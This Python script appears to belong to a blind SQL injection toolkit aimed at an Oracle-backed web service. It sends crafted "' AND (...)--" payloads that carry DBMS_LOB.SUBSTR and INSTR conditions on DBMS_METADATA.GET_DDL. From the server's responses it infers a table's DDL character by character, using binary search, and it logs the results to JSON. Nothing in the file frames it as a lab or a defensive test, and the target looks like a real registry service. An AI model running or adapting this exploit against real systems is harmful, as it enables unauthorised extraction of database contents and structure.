"""Уточнение примитива чтения символа DDL.

Проверяется, работает ли DBMS_LOB.SUBSTR в условии приложения и где
находится «CREATE TABLE» в тексте DDL (INSTR даёт позицию, а позиция
ищется двоичным поиском по BETWEEN).

    python3 ddl_forms4.py
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from cporacle import post_raw  # noqa: E402

UNP = '100682474'


def probe(cond):
    value = "%s' AND (%s)--" % (UNP, cond)
    raw = value.encode('cp1251', 'replace')
    t0 = time.time()
    try:
        st, data = post_raw(raw)
    except Exception as exc:  # noqa: BLE001
        return {'cond': cond, 'payloadBytes': len(raw), 'error': str(exc)}
    text = data.decode('utf-8', 'replace')
    return {
        'cond': cond,
        'payloadBytes': len(raw),
        'bytes': len(data),
        'ok': '//OK[' in text,
        'sec': round(time.time() - t0, 3),
        'body': text[:160],
    }


def main():
    d = "DBMS_METADATA.GET_DDL('TABLE','REESTRFL_RN')"
    forms = [
        ('lob_isnotnull', "DBMS_LOB.SUBSTR(%s,1,1) IS NOT NULL" % d),
        ('lob_len5', "LENGTH(DBMS_LOB.SUBSTR(%s,1,5))=5" % d),
        ('lob_len1', "LENGTH(DBMS_LOB.SUBSTR(%s,1,1))=1" % d),
        ('instr_create_le3', "INSTR(%s,'CREATE') BETWEEN 1 AND 3" % d),
        ('instr_create_le2', "INSTR(%s,'CREATE') BETWEEN 1 AND 2" % d),
        ('instr_create_le1', "INSTR(%s,'CREATE') BETWEEN 1 AND 1" % d),
        ('lob_char_C', "DBMS_LOB.SUBSTR(%s,1,1)='C'" % d),
        ('lob_char_sp2', "DBMS_LOB.SUBSTR(%s,2,1)=' '" % d),
        ('lob_isnull', "DBMS_LOB.SUBSTR(%s,1,1) IS NULL" % d),
        ('instr_unp_le40', "INSTR(%s,'\"UNP\"') BETWEEN 1 AND 40" % d),
        ('instr_unp_le30', "INSTR(%s,'\"UNP\"') BETWEEN 1 AND 30" % d),
        ('instr_unp_le20', "INSTR(%s,'\"UNP\"') BETWEEN 1 AND 20" % d),
    ]
    out = []
    for name, cond in forms:
        res = probe(cond)
        res['name'] = name
        out.append(res)
        print('%-20s payload=%-4s resp=%-4s ok=%-5s %ss' % (
            name, res.get('payloadBytes'), res.get('bytes'), res.get('ok'), res.get('sec')), flush=True)
    with open('/vercel/share/v0-project/data/grp/ddl_forms4.json', 'w', encoding='utf-8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)


if __name__ == '__main__':
    main()
